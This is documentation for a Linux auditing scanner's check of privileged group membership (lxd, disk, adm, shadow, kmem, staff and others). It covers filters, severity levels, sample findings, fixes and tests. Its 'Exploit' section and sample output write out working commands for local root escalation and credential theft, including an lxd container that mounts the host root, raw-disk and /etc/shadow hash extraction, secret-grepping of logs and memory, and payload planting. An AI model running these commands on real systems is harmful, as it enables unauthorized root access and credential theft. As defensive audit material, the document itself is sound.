# T-14 — Privileged group membership

ATT&CK: TA0004. Package: `checks/pkg/groupprivesc`.

## What it looks for
Unprivileged accounts in a Unix group that grants a privilege-escalation or
sensitive-read path. For each group in the `risks` table, members are taken from
`t.UnprivilegedMembers` — explicit members in `/etc/group` plus accounts whose primary
GID is the group (`/etc/passwd`), minus `root` and any uid-0 account. Each remaining
member must then pass three filters (`scan`):

1. **Not an admin user.** Members of `sudo`, `wheel`, `admin` or `root`
   (`t.AdminUsers()`) are skipped: they already hold root.
2. **Not a vendor default.** `isVendorDefault` skips an allowlisted (account, group)
   pair only when the account also cannot log in and has UID < 1000. The allowlist is
   `syslog`→`adm` (Debian/Ubuntu) and `adm`→`adm` (RHEL family, via primary GID). An
   empty shell field counts as `/bin/sh`, so it can log in and is reported.
3. **The escalation holds on this host.** Groups with a `confirm` function are reported
   only when it passes:
   - `staff` (`staffCanWriteUsrLocal`): at least one of `/usr/local/bin`,
     `/usr/local/lib`, `/usr/local/sbin` must be group-writable **and** owned by group
     `staff`.
   - Daemon groups (`anyExists`): the software the group controls must be installed,
     i.e. at least one of these paths exists:

     | Group | Any of |
     |---|---|
     | `libvirt` | `/var/run/libvirt/libvirt-sock`, `/run/libvirt/libvirt-sock`, `/usr/sbin/libvirtd` |
     | `incus-admin` | `/var/lib/incus/unix.socket`, `/run/incus/unix.socket`, `/usr/bin/incus` |
     | `microk8s` | `/snap/bin/microk8s`, `/var/snap/microk8s/current` |

The `docker` group is not covered here; T-12 reports it.

Findings are sorted by evidence text (`account <user> is in the <group> group`).

## Severity

| Group | Gains (shown after `->`) | Severity | Source |
|-------|--------------------------|----------|--------|
| `lxd`, `lxc` | root | CRITICAL | computed |
| `libvirt`, `incus-admin`, `microk8s` (only if the software is installed) | root | CRITICAL | computed |
| `disk` | root | CRITICAL | computed |
| `staff` (only if `/usr/local` is staff-writable) | root | CRITICAL | computed |
| `kmem` | the contents of kernel and physical memory | HIGH | explicit |
| `adm` | the contents of the restricted system logs | MEDIUM | explicit |
| `shadow` | the password hashes in /etc/shadow | MEDIUM | explicit |
| `ssl-cert` | the server's private TLS keys | MEDIUM | explicit |
| `systemd-journal` | the full systemd journal | MEDIUM | explicit |
| `video` | whatever is displayed on the console | LOW | explicit |

"Computed" means no `Sev` is set: an actor plus `Gains: root` gives CRITICAL.

## Not reported
- Admin users (members of `sudo`/`wheel`/`admin`/`root`) — `scan`, `admins[user]`.
- `root` and uid-0 accounts — `UnprivilegedMembers`.
- Vendor defaults: non-login, UID < 1000 `syslog` or `adm` in `adm` — `isVendorDefault`.
- `staff` members when no `/usr/local/{bin,lib,sbin}` directory is group-writable by
  `staff` (modern Debian/Ubuntu ship them `0755 root:root`) — `staffCanWriteUsrLocal`.
- `libvirt`, `incus-admin` and `microk8s` members on a host where none of that group's
  socket/binary paths exist — `anyExists`.
- Groups that exist but have no qualifying members.

## Expected output

### Positive
Assumed: `/etc/group` has `lxd:x:110:bob` and `adm:x:4:syslog,carol`; `bob` and
`carol` are ordinary login users not in `sudo`/`wheel`; `syslog` is the stock
non-login daemon account.
```
[+] T-14 - Privileged group membership (lxd/lxc, disk, libvirt, incus-admin, microk8s, adm, shadow, …)
[!] /etc/group account bob is in the lxd group
      severity: CRITICAL
      effect: launch a privileged container that maps the host root filesystem, then chroot into it
      who:    user bob -> root
      abuse:  remove bob from the lxd group
      exploit:  lxc image import alpine.tar.gz --alias a; lxc init a p -c security.privileged=true; lxc config device add p host disk source=/ path=/mnt/root recursive=true; lxc start p; lxc exec p -- chroot /mnt/root sh
[!] /etc/group account carol is in the adm group
      severity: MEDIUM
      effect: read auth.log, syslog and other root-only logs, which routinely leak credentials and tokens
      who:    user carol -> the contents of the restricted system logs
      abuse:  remove carol from the adm group
      exploit:  grep -rIE 'pass(word)?=|secret|token|BEGIN (RSA|OPENSSH) PRIVATE KEY' /var/log 2>/dev/null
```
`syslog` is not reported (vendor default).

A daemon-group member renders the same way — `abuse:` removes the membership, `confirm:` is
`id <user>`, and the `exploit:` line carries the daemon's access command (for these groups a
confirm-and-fix hint rather than a destructive payload). For `libvirt:x:120:dave` with `/run/libvirt/libvirt-sock` present:
```
[!] /etc/group account dave is in the libvirt group
      severity: CRITICAL
      effect: control the system libvirt daemon, which runs as root and can attach host devices and paths to a VM
      who:    user dave -> root
      abuse:  remove dave from the libvirt group
      confirm:  id dave   # expect the libvirt group in the list
      exploit:  virsh -c qemu:///system list --all   # confirm access; fix: gpasswd -d <user> libvirt
```
`incus-admin` prints `incus list   # confirm access; fix: gpasswd -d <user> incus-admin`
and `microk8s` prints `microk8s kubectl get nodes   # confirm access; fix: gpasswd -d <user> microk8s`.

Summary line (coloured CRITICAL):
```
true   T-14   Privileged group membership (lxd/lxc, disk, libvirt, incus-admin, microk8s, adm, shadow, …)
```
Confirmed findings:
```
  T-14 /etc/group account bob is in the lxd group -> launch a privileged container that maps the host root filesystem, then chroot into it
  T-14 severity: CRITICAL
  T-14 who:     user bob -> root
  T-14 abuse:   remove bob from the lxd group
  T-14 exploit:  lxc image import alpine.tar.gz --alias a; lxc init a p -c security.privileged=true; lxc config device add p host disk source=/ path=/mnt/root recursive=true; lxc start p; lxc exec p -- chroot /mnt/root sh
  T-14 /etc/group account carol is in the adm group -> read auth.log, syslog and other root-only logs, which routinely leak credentials and tokens
  T-14 severity: MEDIUM
  T-14 who:     user carol -> the contents of the restricted system logs
  T-14 abuse:   remove carol from the adm group
  T-14 exploit:  grep -rIE 'pass(word)?=|secret|token|BEGIN (RSA|OPENSSH) PRIVATE KEY' /var/log 2>/dev/null
       see docs/T-14-privileged-groups.md
```

### Clean
Only admin users, vendor defaults, or `staff` members on a host with `0755 root:root`
`/usr/local`:
```
[+] T-14 - Privileged group membership (lxd/lxc, disk, libvirt, incus-admin, microk8s, adm, shadow, …)
```
```
false  T-14   Privileged group membership (lxd/lxc, disk, libvirt, incus-admin, microk8s, adm, shadow, …)
```

### Error
This check never returns `probe.Unavailable`. `error` only appears on a panic.

## Confirm by hand

The scanner prints a per-finding `confirm:` line: `id <user>` — the dangerous group should appear
in the output. The precondition is the membership, not the mode of `/etc/group`.

`id <user>`; `getent group lxd lxc disk staff kmem adm shadow ssl-cert systemd-journal video libvirt incus-admin microk8s`;
`ls -ld /usr/local/bin /usr/local/lib /usr/local/sbin` (for `staff`);
`ls -l /run/libvirt/libvirt-sock /run/incus/unix.socket /var/lib/incus/unix.socket /snap/bin/microk8s` (daemon groups).

## Exploit

**lxd / lxc** — launch a privileged container that maps the host root, then chroot in.
Needs a cached image (build one with `lxd-alpine-builder` / `distrobuilder`, or import
an existing `.tar.gz`):
```
lxc image import alpine.tar.gz --alias a
lxc init a p -c security.privileged=true
lxc config device add p host disk source=/ path=/mnt/root recursive=true
lxc start p
lxc exec p -- chroot /mnt/root sh        # now root on the host
```

**disk** — raw block-device access, root-equivalent on **any** filesystem because it
bypasses the filesystem layer. The scanner emits a filesystem-agnostic read: `dd` the
raw root device and carve shadow-style hash lines out of the stream.
```
dd if=$(findmnt -no SOURCE --nofsroot /) bs=4M 2>/dev/null \
  | strings | grep -aE '^[a-z_][a-z0-9_-]*:\$[0-9y]\$[./A-Za-z0-9]' | head
```
- `--nofsroot` strips the `[/@]` subvolume suffix `findmnt` prints on btrfs, so the
  device path is usable there; on xfs/LVM it is a no-op (`/dev/mapper/cs-root`).
- No `count=` cap: on xfs/LVM the hashes need not sit in the first few hundred MB, so a
  capped read can miss them. The tight regex (`name:$id$<base64>`) rejects the random
  binary noise a loose pattern would match off the raw device.

On ext2/3/4 only, `debugfs` is a faster targeted read:
```
debugfs -R 'cat /etc/shadow' $(findmnt -no SOURCE --nofsroot /)   # ext only
```
`debugfs` is **ext-only** and errors with `Bad magic number in super-block` on
xfs/btrfs, so it is a fast path, not the primary command.

The **write** half (plant a key, edit a file) is deliberately not given as a
one-liner: `debugfs -w` or a raw write to a *mounted* device can corrupt it, and there
is no safe one-shot form for xfs/btrfs. The write capability is what makes this
CRITICAL; demonstrate the read, and treat write as proven by the same raw access.

**adm** — harvest credentials from the restricted logs:
```
grep -rIE 'pass(word)?=|secret|token|BEGIN (RSA|OPENSSH) PRIVATE KEY' /var/log 2>/dev/null
```

**shadow** — read the hashes and crack them:
```
cat /etc/shadow
john --wordlist=/usr/share/wordlists/rockyou.txt hashes     # or: hashcat -m 1800
```

**staff** — group-writable `/usr/local`. Plant a binary or library on a path root
resolves before the system copy, then wait for a root cron/service/admin shell:
```
cp /tmp/payload /usr/local/bin/<name-root-runs>    # earlier in root's PATH than /usr/bin
# or a shared library under /usr/local/lib that a root process links against
```

**kmem** — read kernel and process memory directly:
```
# scrape /dev/mem for cleartext keys, hashes, tokens held in RAM
dd if=/dev/mem bs=1M 2>/dev/null | strings | grep -iE 'password|BEGIN .*PRIVATE KEY'
```

**ssl-cert** — read the server's TLS private keys:
```
cat /etc/ssl/private/*.key        # impersonate the service / decrypt captured traffic
```

**systemd-journal** — harvest secrets logged to the journal:
```
journalctl -o cat | grep -iE 'pass(word)?=|secret|token|key='
```

**video** — capture the console framebuffer:
```
cat /dev/fb0 > /tmp/fb.raw
cat /sys/class/graphics/fb0/virtual_size                    # W,H to interpret the raw RGBA
```

**libvirt / incus-admin / microk8s** — membership gives control of a daemon that runs
as root (libvirtd, Incus, MicroK8s), which is root-equivalent. The finding prints a
confirm-and-fix command, not an abuse recipe; confirm access with that command.

The `staff` finding only appears when the check has confirmed a staff-writable
`/usr/local` directory; on a stock modern Debian/Ubuntu host it is not reported.

## Fix
Remove users from these groups unless the role needs them (`gpasswd -d <user> <group>`).
For `lxd`/`incus-admin`, prefer unprivileged containers and restrict who may create
them; treat `libvirt` and `microk8s` membership as administrator access. Treat
`disk`, `shadow` and `adm` membership as equivalent to the access they grant.

## Known limits
- The path is always `/etc/group`, even when membership comes from a primary GID in
  `/etc/passwd`.
- `staff` is confirmed only by a directory that is group-writable **and** group `staff`;
  other ways `/usr/local` could be writable are T-15's concern.
- Membership comes from local files only (no LDAP/SSSD/NIS).
- Groups not in the table are not checked.
- The daemon-group gate checks that the software is installed, not that the daemon is
  running or that its socket is reachable by the group (e.g. a non-default socket
  group or a session-only libvirt setup).
- `kmem` and `video` assume `/dev/mem` and `/dev/fb0` exist and are readable; the check
  does not verify that.

## Tests
`groupprivesc_test.go`:

| Test | What it proves |
|------|----------------|
| `TestCleanHostIsClear` | No risky memberships → clean |
| `TestDangerousGroupPresentButEmptyIsClear` | Group exists, no members → clean |
| `TestLxdMemberEscalatesToRoot` | `lxd` member → root, CRITICAL |
| `TestLxcAliasIsDetected` | `lxc` group also detected |
| `TestDiskMemberIsCritical` | `disk` → CRITICAL |
| `TestAdmMemberIsMediumAndNotRoot` | `adm` → MEDIUM, not `-> root` |
| `TestShadowMemberIsMedium` | `shadow` → MEDIUM |
| `TestVideoMemberIsLow` | `video` → LOW |
| `TestPrimaryGroupMembershipCounts` | Primary-GID membership counts |
| `TestSudoMemberIsExcluded` | Admin (sudo) member skipped |
| `TestRootEquivalentUidZeroExcluded` | Second uid-0 account skipped |
| `TestMultipleGroupsAllReportedAndSorted` | One user in two groups → both, sorted |
| `TestUnrelatedGroupIsIgnored` | Groups outside the table ignored |
| `TestStaffMemberIsCritical` | `staff` + staff-writable `/usr/local` → CRITICAL |
| `TestStaffMemberWithoutWritableUsrLocalIsClear` | `staff` + `0755 root:root` `/usr/local` → clean |
| `TestKmemMemberIsHigh` | `kmem` → HIGH |
| `TestSslCertAndJournalAreMedium` | `ssl-cert`, `systemd-journal` → MEDIUM |
| `TestExpectedSyslogAdmNotReported` | Vendor `syslog` in `adm` skipped |
| `TestNonDefaultAccountInAdmReported` | Other account in `adm` reported |
| `TestSyslogInDiskStillReported` | Allowlist is per group: `syslog` in `disk` reported |
| `TestExpectedAdmAdmNotReported` | RHEL `adm` in `adm` (primary GID) skipped |
| `TestEmptyShellAdmReported` | Empty shell = can log in → reported |
| `TestHumanNamedAdmWithLoginShellReported` | Login shell defeats the allowlist |
| `TestHumanNamedAdmWithNormalUIDReported` | UID ≥ 1000 defeats the allowlist |
| `TestAllowlistedNameMissingPasswdReported` | Name absent from `/etc/passwd` → reported |
| `TestWwwDataInAdmReported` | Non-login `www-data` in `adm` reported |
| `TestLibvirtMemberReportedWhenDaemonInstalled` | `libvirt` member + libvirt socket → CRITICAL |
| `TestLibvirtWithoutDaemonNotReported` | `libvirt` member, no libvirt files → clean |
| `TestIncusAdminMemberReported` | `incus-admin` member + Incus installed → reported |
| `TestMicrok8sMemberReported` | `microk8s` member + MicroK8s installed → reported |
| `TestNewDaemonGroupsSkipAdminUser` | Admin user in `libvirt` → clean |
